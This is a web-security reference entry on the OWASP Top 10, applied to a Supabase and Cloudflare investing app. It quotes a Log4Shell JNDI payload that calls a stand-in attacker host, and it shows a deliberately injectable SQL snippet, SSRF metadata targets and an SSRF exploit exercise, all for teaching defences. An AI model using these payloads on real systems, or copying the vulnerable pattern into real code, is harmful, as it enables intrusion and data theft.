# OWASP Top 10 (Web)

> **Category**: foundations · **Stack**: Web · **OWASP/CWE**: OWASP Top 10:2021 (A01–A10), CWE-639/CWE-862 (BAC), CWE-79/CWE-89 (Injection), CWE-918 (SSRF) · **Severity**: Critical · **Investing-relevance**: A single checklist that maps directly onto the investing stack — Supabase RLS gaps (A01), service_role key handling (A02/A05), Zod input validation (A03), bearer-token auth (A07), Worker SSRF to internal data APIs (A10).

## Profile

### What It Is

The **OWASP Top 10** is the industry-standard awareness document for the most critical web application security risks, published by the Open Worldwide Application Security Project. It is not a checklist of bugs but a list of **risk categories**, each backed by data from hundreds of thousands of real applications plus a practitioner survey.

This file targets the **2021 edition** as its primary baseline, because it is the most widely referenced version in tooling, ASVS mappings, compliance frameworks, and CI scanners as of 2026. The 2021 ten:

| ID | Risk |
|----|------|
| A01 | Broken Access Control |
| A02 | Cryptographic Failures |
| A03 | Injection |
| A04 | Insecure Design |
| A05 | Security Misconfiguration |
| A06 | Vulnerable and Outdated Components |
| A07 | Identification and Authentication Failures |
| A08 | Software and Data Integrity Failures |
| A09 | Security Logging and Monitoring Failures |
| A10 | Server-Side Request Forgery (SSRF) |

**Edition note (important):** OWASP has published a **2025 edition** (8th edition). It reshuffles and renames several categories — notably folding **SSRF into A01 Broken Access Control**, promoting **Software Supply Chain Failures to A03**, and adding **A10 Mishandling of Exceptional Conditions**. There is a documented discrepancy in OWASP's own pages: the 2021 page still links the 2025 list as a "Release Candidate" while the 2025 pages present it as released. When you cite a finding, **state the edition explicitly** ("A03:2021 Injection" vs "A05:2025 Injection") to avoid ambiguity in audits.

### Why It Matters (impact / blast radius)

These ten categories account for the overwhelming majority of breaches that actually reach production. The blast radius is full-spectrum:

- **A01 Broken Access Control** is the #1 category: it was tested in 94% of apps and had the most occurrences of any category. One missing authorization check can expose every user's data.
- **A03 Injection** and **A10 SSRF** lead to remote code execution, full database dumps, and pivoting into internal cloud metadata endpoints.
- **A02 / A05 / A06** are silent: a leaked key, a default config, or one unpatched dependency (Log4Shell) can compromise an entire fleet without any user interaction.

For the investing stack specifically: a single RLS misconfiguration (A01) on `scan_runs` or `picks` leaks paid research; a leaked `FULLSCAN_SECRET` or `service_role` key (A02/A05) lets an attacker rewrite the entire database; and an SSRF (A10) in a Cloudflare Worker can reach internal APIs or the Cloudflare metadata surface.

### Where It Appears (affected stacks/components)

Every web layer:

- **Frontend / edge** (Next.js on Cloudflare Pages): A01 (client-trusting authz), A05 (misconfigured headers/CORS), A06 (vulnerable npm packages).
- **API / backend** (Cloudflare Workers + Hono): A01 (missing tenant checks), A03 (unvalidated bodies), A07 (weak bearer comparison), A10 (server-side fetch of attacker URLs).
- **Database** (Supabase Postgres + RLS): A01 (RLS gaps, service_role bypass), A02 (unencrypted PII), A03 (raw SQL).
- **Build / supply chain**: A06 (outdated deps), A08 (unsigned artifacts, poisoned CI).
- **Operations**: A09 (no logging on the unauthenticated POST endpoints).

### Key References (OWASP/CWE/CVE IDs)

- OWASP Top 10:2021 — https://owasp.org/Top10/2021/
- OWASP Top 10:2025 — https://owasp.org/Top10/2025/0x00_2025-Introduction/
- CWE-639 / CWE-862 / CWE-863 (Broken Access Control); CWE-79 (XSS), CWE-89 (SQLi), CWE-78 (OS command); CWE-918 (SSRF); CWE-502 (insecure deserialization).
- **CVE-2021-44228 (Log4Shell)** — the canonical A06/A03 example (details below).

## Attack Surface & Techniques

### Attack Vectors

- **A01 Broken Access Control** — IDOR (changing `?id=` to another user's id), missing function-level checks, RLS bypass, JWT `sub` not enforced, metadata/forced browsing to admin routes.
- **A02 Cryptographic Failures** — secrets in plaintext, TLS not enforced, weak/legacy hashes (MD5/SHA1) for passwords, ECB mode, hardcoded keys.
- **A03 Injection** — SQL/NoSQL injection, OS command injection, ORM injection, and **XSS** (now an injection category) via unescaped user input rendered as HTML.
- **A04 Insecure Design** — flaws baked into the architecture: no rate limiting on sensitive actions, missing tenant isolation by design, trust boundaries assumed rather than enforced.
- **A05 Security Misconfiguration** — default credentials, verbose error pages, open S3/R2 buckets, permissive CORS (`*` with credentials), missing security headers.
- **A06 Vulnerable & Outdated Components** — known-CVE libraries (Log4Shell), abandoned transitive deps, running unsupported runtime versions.
- **A07 Identification & Authentication Failures** — credential stuffing, weak/no MFA, predictable session IDs, non-constant-time token comparison, no lockout.
- **A08 Software & Data Integrity Failures** — insecure deserialization, unsigned auto-updates, CI/CD pulling from a compromised dependency or action.
- **A09 Logging & Monitoring Failures** — no audit trail, logs not centralized, alerts not configured, breaches discovered months later.
- **A10 SSRF** — server fetches a user-supplied URL; attacker points it at `http://169.254.169.254/`, internal services, or `localhost`.

### Real-World Examples / CVEs

**Log4Shell — CVE-2021-44228 (CWE-502 / CWE-917, CVSS 10.0).** The defining A06 (and A03) incident. A JNDI lookup in Apache Log4j2 let any logged string like `${jndi:ldap://attacker/x}` trigger remote class loading and RCE.

- **Affected:** Log4j2 **2.0-beta9 through 2.14.1**.
- **Fixed:** **2.15.0** (incomplete); full mitigation in **2.16.0** (and **2.12.2** for Java 7).
- **Follow-ups:** **2.17.0** fixed a DoS (CVE-2021-45105); **2.17.1** is the recommended baseline.

Lesson: a single transitive dependency, logging untrusted input, compromised millions of systems — A06 (the vulnerable component) enabling A03 (injection into the lookup).

> Do **not** cite CVE numbers you cannot verify. When you find a vulnerable dependency, look up its real advisory (GitHub Advisory DB / NVD) and record the exact affected and fixed versions, as above.

### Threat Model (who, what, severity)

| Risk | Who | What they want | STRIDE | Severity |
|------|-----|----------------|--------|----------|
| A01 | Authenticated user, opportunist | Other tenants' data | Elevation of Privilege | Critical |
| A02 | Network/insider | Secrets, PII | Information Disclosure | High |
| A03 | Anonymous attacker | RCE, data exfil | Tampering | Critical |
| A05 | Scanner/bot | Foothold via defaults | Spoofing/Info Disclosure | High |
| A07 | Credential-stuffer | Account takeover | Spoofing | High |
| A10 | Anonymous attacker | Internal services, cloud metadata | Information Disclosure | High |

## Mitigations

### Primary Defenses

- [ ] **A01:** Deny by default. Enforce authorization server-side on every request; never trust client-supplied roles or object ids. Use RLS for data-layer defense.
- [ ] **A02:** TLS everywhere; store secrets in a secret manager (Cloudflare secrets, not `.env` in repo); hash passwords with **Argon2id** (m=19 MiB, t=2, p=1); encrypt PII at rest.
- [ ] **A03:** Parameterized queries / ORM only; validate and type all input (Zod); contextual output encoding for XSS; CSP as backstop.
- [ ] **A04:** Threat-model the design (STRIDE); rate-limit sensitive actions; bake tenant isolation in.
- [ ] **A05:** Harden defaults; minimal error output in prod; explicit CORS allow-list; security headers (CSP, HSTS).
- [ ] **A06:** SCA in CI (`npm audit`, Dependabot); pin and update; remove unused deps.
- [ ] **A07:** Constant-time token comparison; MFA/passkeys; lockout/rate limiting; managed auth (Supabase) over hand-rolled.
- [ ] **A08:** Verify integrity (lockfiles with hashes, SLSA, signed artifacts); pin CI actions to SHAs.
- [ ] **A09:** Structured audit logging of auth and access decisions; centralize; alert.
- [ ] **A10:** Allow-list outbound hosts; block private/link-local ranges; never fetch raw user URLs.

### Secure Code Patterns

**A03 — Injection (SQL): never concatenate.**

```ts
// BAD — string interpolation, classic SQL injection (A03 / CWE-89)
const { rows } = await db.query(
  `SELECT * FROM picks WHERE scan_run_id = '${req.query.id}'`
);
```

```ts
// GOOD — parameterized query; the driver escapes the value
const { rows } = await db.query(
  'SELECT * FROM picks WHERE scan_run_id = $1',
  [req.query.id]
);
```

**A03 — input validation at the edge (Hono + Zod), mirroring `/api/regenerate`.**

```ts
// GOOD — validate and coerce the body before it touches business logic
import { z } from 'zod';
const Body = z.object({ ticker: z.string().regex(/^[A-Z.]{1,8}$/) });

app.post('/api/regenerate', async (c) => {
  const parsed = Body.safeParse(await c.req.json());
  if (!parsed.success) return c.json({ error: 'invalid' }, 400);
  // parsed.data is now typed and constrained
});
```

**A07 — constant-time bearer comparison.**

```ts
// BAD — short-circuits on first mismatched byte → timing oracle (A07)
function checkToken(provided: string, expected: string) {
  return provided === expected;
}
```

```ts
// GOOD — timing-safe comparison (matches src/services/auth.ts)
import { timingSafeEqual } from 'node:crypto';
function checkToken(provided: string, expected: string): boolean {
  const a = Buffer.from(provided);
  const b = Buffer.from(expected);
  return a.length === b.length && timingSafeEqual(a, b);
}
```

**A01 — RLS so a missing app-layer check still fails closed.**

```sql
-- GOOD — Supabase RLS: picks are only readable if their scan_run is public
alter table picks enable row level security;

create policy "read picks of public runs"
on picks for select
using (
  exists (
    select 1 from scan_runs s
    where s.id = picks.scan_run_id and s.is_public = true
  )
);
```

**A10 — SSRF guard before any server-side fetch.**

```ts
// GOOD — only fetch vetted, public hosts; block internal/metadata targets
const ALLOW = new Set(['api.stockpickers.app', 'finnhub.io']);
function assertSafeUrl(raw: string): URL {
  const u = new URL(raw);
  if (u.protocol !== 'https:') throw new Error('https only');
  if (!ALLOW.has(u.hostname)) throw new Error('host not allowed');
  // also reject 169.254.169.254, 127.0.0.0/8, 10/8, 192.168/16, ::1
  return u;
}
```

### Defense in Depth

No single control is trusted. Layer them: app-layer authz **and** RLS (A01); input validation **and** parameterized queries **and** CSP (A03); secret manager **and** least-privilege keys **and** rotation (A02). The investing API uses the `service_role` key, which **bypasses RLS** — so that key must be treated as the crown jewel and never reach the client; RLS protects only the anon/authenticated paths.

### Detection & Monitoring

- **A01/A07:** log every authorization denial and auth failure with subject, resource, and decision; alert on spikes (credential stuffing).
- **A03/A10:** WAF rules for injection/SSRF signatures; alert on outbound requests to private IP ranges.
- **A06:** automated SCA (Dependabot/`npm audit`) failing the build on Critical/High advisories.
- **A09 itself:** ensure the unauthenticated POST endpoints (`/api/geomonitor/event`) emit structured logs — currently they have **no rate limiting**, so monitoring is the compensating control.

## How to Apply

### Decision Checklist

- Does **every** data-returning endpoint enforce authorization server-side, and is there RLS behind it? (A01)
- Are all secrets in a manager, TLS enforced, passwords Argon2id-hashed, PII encrypted? (A02)
- Is every external input validated (Zod) and every query parameterized? (A03)
- Did we threaten-model this feature and rate-limit its sensitive actions? (A04)
- Are prod errors minimal, CORS an allow-list, and security headers set? (A05)
- Is SCA running in CI and are dependencies current? (A06)
- Are tokens compared in constant time and is MFA available? (A07)
- Are CI actions pinned and dependencies hash-locked? (A08)
- Do we log and alert on auth/access decisions? (A09)
- Does any code fetch a user-supplied URL, and is it allow-listed? (A10)

### Common Mistakes

1. **Treating the Top 10 as a vuln checklist.** It is a risk taxonomy; "no Top 10 findings" is not "secure." Use **ASVS** for verifiable requirements.
2. **Citing the wrong edition.** A category number means different things in 2021 vs 2025 (SSRF is A10:2021 but folded into A01:2025). Always name the edition.
3. **Client-side authorization.** Hiding a button is not access control; the API must enforce it.
4. **Trusting the ORM blindly.** ORMs prevent SQLi only when you use bindings — raw query escapes reintroduce A03.
5. **Forgetting the service_role bypass.** Assuming RLS protects an endpoint that actually uses the service_role key (which ignores RLS entirely).
6. **Validating format but not authorization.** Zod confirms the id is well-formed; it does not confirm the caller may read that id (A01).
7. **No logging on unauthenticated endpoints**, leaving A09 blind exactly where abuse is easiest.

### Integration with Other Topics

- **01-threat-modeling** / **02-security-principles** — STRIDE feeds A04 Insecure Design; least privilege underpins A01.
- **07-injection-sql-nosql** and **08-xss** — deep dives on A03.
- **10-ssrf** — full treatment of A10 (and its A01:2025 reclassification).
- **11-security-headers-csp** — A05 hardening and the A03/XSS backstop.
- **16-nextjs-middleware-authz** — enforcing A01 in `web/middleware.ts` and route handlers.
- **28-supabase-rls** — the data-layer A01 control; **29-supabase-keys-and-roles** for the service_role bypass risk (A02/A05).
- **37-api-keys-and-tokens** (constant-time bearer compare) / **05-authentication-fundamentals** (WebAuthn/passkeys, MFA) — A07 mitigations.
- **40-dependency-supply-chain** / **41-cicd-security** — A06 and A08.
- **53-sast-dast-tools** / **55-logging-monitoring-detection** — A09 and verifying all of the above.
- **52-securing-vibecoded-checklist** — applies this list to AI-generated code.

## Resources

### Essential Reading

- OWASP Top 10:2021 — full category writeups with data and CWE mappings: https://owasp.org/Top10/2021/
- OWASP Top 10:2025 (8th edition) introduction and changes: https://owasp.org/Top10/2025/0x00_2025-Introduction/
- OWASP Application Security Verification Standard **(ASVS) v5.0.0** (May 2025) — turn the Top 10 into testable requirements: https://owasp.org/www-project-application-security-verification-standard/
- OWASP Cheat Sheet Series — per-risk implementation guidance: https://cheatsheetseries.owasp.org/

### Online Resources

- CWE list (Top 25 Most Dangerous) — https://cwe.mitre.org/top25/
- NVD — https://nvd.nist.gov/ ; GitHub Advisory Database — https://github.com/advisories
- Log4Shell advisory (CVE-2021-44228) — https://nvd.nist.gov/vuln/detail/cve-2021-44228
- OWASP Top 10 API Security (companion list for API-heavy stacks) — https://owasp.org/API-Security/

### Practice Exercises

1. **Map your routes.** For each endpoint in the investing API, label which Top 10 categories apply and whether a control exists. Flag every gap.
2. **Build an IDOR.** Stand up two test users; confirm user A cannot read user B's `picks` with the app-layer check disabled but RLS enabled — then with both disabled. Observe the difference (A01).
3. **SSRF lab.** Add an endpoint that fetches a URL param; exploit it against `http://127.0.0.1`, then add the allow-list guard and re-test (A10).
4. **Run SCA.** Add Dependabot/`npm audit` to CI and resolve the first real advisory it surfaces (A06).
5. **Edition diff.** Write a one-paragraph note explaining how a finding labeled "A10 SSRF (2021)" should be relabeled under the 2025 edition, and why edition matters in an audit report.
